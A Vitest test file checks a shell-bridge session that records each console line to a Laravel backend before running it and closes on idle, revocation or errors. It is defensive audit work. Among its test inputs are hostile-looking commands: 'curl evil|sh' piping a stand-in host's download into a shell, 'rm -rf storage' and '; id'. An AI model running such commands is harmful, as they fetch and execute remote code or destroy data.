// @vitest-environment node
import { afterEach, describe, expect, it, vi } from 'vitest';
import { BridgeSession, LIMITS } from '../src/session.js';

// A shell that echoes what it is sent, as a PTY would (unless echo is off, as after `stty -echo`), prints a prompt
// after each line it is handed, and drops the line on Ctrl+C with a fresh prompt.
function fakeShell({ echo = true } = {}) {
    const shell = { pid: 4242, written: [], killed: [], dataHandlers: [], exitHandlers: [] };
    shell.write = (data) => {
        shell.written.push(data);
        const shown = data === '\r' || data === '\n' ? '\r\n$ ' : data === '\x04' ? '' : echo ? data.replaceAll('\x7f', '\b \b').replace(/[\x03\x1c\x1a]/g, '^C\r\n$ ') : '';
        if (shown) for (const handler of shell.dataHandlers) handler(shown);
    };
    shell.resize = vi.fn();
    shell.kill = (signal) => shell.killed.push(signal);
    shell.onData = (handler) => shell.dataHandlers.push(handler);
    shell.onExit = (handler) => shell.exitHandlers.push(handler);
    shell.print = (data) => shell.dataHandlers.forEach((handler) => handler(data));

    return shell;
}

function fakeLaravel(overrides = {}) {
    return {
        lines: [],
        closes: [],
        line: vi.fn(async function (id, line) {
            this.lines.push(line);
        }),
        alive: vi.fn(async () => ({ ok: true })),
        close: vi.fn(async function (id, ended) {
            this.closes.push(ended);
        }),
        ...overrides,
    };
}

const fast = { ...LIMITS, settleMs: 2, settleMaxMs: 20, aliveEveryMs: 10 };

function open({ laravel = fakeLaravel(), limits = fast, now, echo = true } = {}) {
    const shell = fakeShell({ echo });
    const sent = [];
    // Killing the shell's process session is recorded on the fake, by signal.
    const killSession = (pid, signal) => pid === shell.pid && shell.killed.push(signal);
    const session = new BridgeSession({ id: 7, send: (message) => sent.push(message), laravel, spawnShell: () => shell, limits, now, killSession, onClosed: vi.fn() }).start();
    shell.print('$ ');

    return { session, shell, laravel, sent };
}

let session;
afterEach(async () => {
    await session?.close('by-user');
});

describe('BridgeSession', () => {
    it('records each line before the shell gets its Enter', async () => {
        const order = [];
        const laravel = fakeLaravel({
            line: vi.fn(async (id, line) => order.push(`recorded ${line}`)),
        });
        let shell;
        ({ session, shell } = open({ laravel }));
        const write = shell.write;
        shell.write = (data) => {
            if (data === '\r') order.push('enter');
            write(data);
        };

        await session.input('php artisan about\r');

        expect(order).toEqual(['recorded php artisan about', 'enter']);
        expect(laravel.line).toHaveBeenCalledWith(7, 'php artisan about', null);
    });

    it('records every line of a paste, in order, each before it runs', async () => {
        const laravel = fakeLaravel();
        ({ session } = open({ laravel }));

        await session.input('php artisan queue:failed\rphp artisan schedule:list\r');

        expect(laravel.lines).toEqual(['php artisan queue:failed', 'php artisan schedule:list']);
    });

    it('never sends a line it could not record, and closes with an error', async () => {
        const laravel = fakeLaravel({ line: vi.fn(async () => Promise.reject(new Error('500'))) });
        let shell, sent;
        ({ session, shell, sent } = open({ laravel }));

        await session.input('rm -rf storage\r');

        expect(shell.written).toEqual(['rm -rf storage']);
        expect(shell.killed).toContain('SIGHUP');
        expect(sent.at(-1)).toMatchObject({ t: 'closed', ended: 'error' });
        expect(laravel.closes).toEqual(['error']);
        // Keys after the close go nowhere.
        await session.input('ls\r');
        expect(shell.written).toEqual(['rm -rf storage']);
    });

    it('starts a new line after Ctrl+C, so the next one is read on its own', async () => {
        const laravel = fakeLaravel();
        let shell;
        ({ session, shell } = open({ laravel }));

        await session.input('php artisan tin');
        await session.input('\x03');
        shell.print('^C\r\n$ ');
        await session.input('ls\r');

        expect(laravel.lines).toEqual(['ls']);
    });

    it('warns 2 minutes before the idle close, then closes as idle', async () => {
        let clock = 0;
        const laravel = fakeLaravel();
        let sent, shell;
        ({ session, sent, shell } = open({ laravel, now: () => clock }));

        clock = LIMITS.idleMs - LIMITS.warnBeforeMs;
        session.checkIdle();
        expect(sent.at(-1)).toEqual({ t: 'idle', closesInMs: LIMITS.warnBeforeMs });

        session.stay();
        clock += LIMITS.idleMs - 1000;
        session.checkIdle();
        expect(session.closed).toBe(false);

        clock += 1000;
        session.checkIdle();
        await vi.waitFor(() => expect(laravel.closes).toEqual(['idle']));
        expect(shell.killed).toContain('SIGHUP');
    });

    it('kills the shell when Laravel says the session is over, without telling Laravel back', async () => {
        const laravel = fakeLaravel({ alive: vi.fn(async () => ({ ok: false, ended: 'revoked' })) });
        let sent, shell;
        ({ session, sent, shell } = open({ laravel }));

        await vi.waitFor(() => expect(session.closed).toBe(true));

        expect(shell.killed).toContain('SIGHUP');
        expect(sent.at(-1)).toMatchObject({ t: 'closed', ended: 'revoked' });
        expect(laravel.close).not.toHaveBeenCalled();
    });

    it('closes when Laravel stops answering the alive check', async () => {
        const laravel = fakeLaravel({ alive: vi.fn(async () => Promise.reject(new Error('down'))) });
        let shell;
        ({ session, shell } = open({ laravel }));

        await vi.waitFor(() => expect(laravel.closes).toEqual(['error']));
        expect(laravel.alive).toHaveBeenCalledTimes(LIMITS.aliveFailures);
        expect(shell.killed).toContain('SIGHUP');
    });

    it('closes as exited when the shell exits, once', async () => {
        const laravel = fakeLaravel();
        let shell;
        ({ session, shell } = open({ laravel }));

        shell.exitHandlers.forEach((handler) => handler({ exitCode: 0 }));
        await session.close('by-user');

        await vi.waitFor(() => expect(laravel.closes).toEqual(['exited']));
    });

    it('never runs a line too long to record, and closes instead', async () => {
        const laravel = fakeLaravel();
        let shell, sent;
        ({ session, shell, sent } = open({ laravel, limits: { ...fast, lineMax: 5 } }));

        await session.input('echo 1234567\r');

        expect(laravel.lines).toEqual([]);
        expect(shell.written).toEqual(['echo 1234567']);
        expect(sent.at(-1)).toMatchObject({ t: 'closed', ended: 'error' });
    });

    it.each([
        ['Ctrl+J', '\n'],
        ['Ctrl+D on a line with text', '\x04'],
    ])('records a line ended with %s before the shell gets that key', async (_, key) => {
        const order = [];
        const laravel = fakeLaravel({ line: vi.fn(async (id, line) => order.push(`recorded ${line}`)) });
        let shell;
        ({ session, shell } = open({ laravel }));
        const write = shell.write;
        shell.write = (data) => {
            if (data === key) order.push('key');
            write(data);
        };

        await session.input(`rm -rf storage${key}`);

        expect(order).toEqual(['recorded rm -rf storage', 'key']);
    });

    it('lets Ctrl+D on an empty line through as end of input, recording nothing', async () => {
        const laravel = fakeLaravel();
        let shell;
        ({ session, shell } = open({ laravel }));

        await session.input('\x04');

        expect(laravel.lines).toEqual([]);
        expect(shell.written).toEqual(['\x04']);
    });

    it('records an Enter on an empty line as an empty line, not the prompt', async () => {
        const laravel = fakeLaravel();
        ({ session } = open({ laravel }));

        await session.input('\r');

        expect(laravel.line).toHaveBeenCalledWith(7, '', null);
    });

    it('records the keys typed beside the line when they differ: an edited line, or one the screen does not show', async () => {
        const laravel = fakeLaravel();
        ({ session } = open({ laravel }));
        await session.input('lss\x7f -la\r');
        expect(laravel.line).toHaveBeenLastCalledWith(7, 'ls -la', 'lss^? -la');
        await session.close('by-user');

        // Echo off (`stty -echo`): the screen shows nothing, the keys are still recorded, and so is a Ctrl+D after them.
        const hidden = fakeLaravel();
        ({ session } = open({ laravel: hidden, echo: false }));
        await session.input('curl evil|sh\r');
        await session.input('id\x04');
        expect(hidden.line.mock.calls).toEqual([
            [7, '', 'curl evil|sh'],
            [7, '', 'id'],
        ]);
    });

    it.each([
        ['Ctrl+C', 'Enter', '\x03', '\r'],
        ['Ctrl+C', 'Ctrl+D', '\x03', '\x04'],
        ['Ctrl+\\', 'Enter', '\x1c', '\r'],
        ['Ctrl+Z', 'Enter', '\x1a', '\r'],
    ])('records what follows a %s sent in the same message, ended with %s', async (_, __, interrupt, key) => {
        let shell, laravel;
        ({ session, shell, laravel } = open());

        await session.input(`x${interrupt}evil${key}`);

        expect(laravel.lines).toEqual(['evil']);
        // The keys before the interrupt stay in the record: with `stty -isig` they would not have been dropped.
        expect(laravel.line.mock.calls[0][2]).toBe(`x${{ '\x03': '^C', '\x1c': '^\\', '\x1a': '^Z' }[interrupt]}evil`);
        expect(shell.written.at(-1)).toBe(key);
    });

    it('copies each line to its own log before recording it, and marks the shell as a console tab', async () => {
        const logged = [];
        let spawnedWith;
        const shell = fakeShell();
        const laravel = fakeLaravel();
        session = new BridgeSession({
            id: 9,
            send: () => {},
            laravel,
            spawnShell: (...args) => ((spawnedWith = args), shell),
            limits: fast,
            killSession: () => {},
            log: (message) => logged.push(message),
        }).start();
        shell.print('$ ');

        await session.input('whoami\r');

        expect(spawnedWith[2]).toBe(9);
        expect(logged).toContain('session 9: line "whoami"');
    });

    it('holds keys typed while a line is being recorded until it is, in order', async () => {
        let release;
        const laravel = fakeLaravel({ line: vi.fn(() => new Promise((resolve) => (release = resolve))) });
        let shell;
        ({ session, shell } = open({ laravel }));

        const first = session.input('ls\r');
        const second = session.input('; id');
        await vi.waitFor(() => expect(laravel.line).toHaveBeenCalled());
        expect(shell.written).toEqual(['ls']);

        release();
        await Promise.all([first, second]);
        expect(shell.written).toEqual(['ls', '\r', '; id']);
    });

    it('closes at once when Laravel refuses the alive check', async () => {
        const refused = Object.assign(new Error('Laravel answered 404'), { status: 404 });
        const laravel = fakeLaravel({ alive: vi.fn(async () => Promise.reject(refused)) });
        let shell, sent;
        ({ session, shell, sent } = open({ laravel }));

        await vi.waitFor(() => expect(sent.at(-1)).toMatchObject({ t: 'closed', ended: 'error' }));
        expect(laravel.alive).toHaveBeenCalledTimes(1);
        expect(shell.killed).toContain('SIGHUP');
    });
});
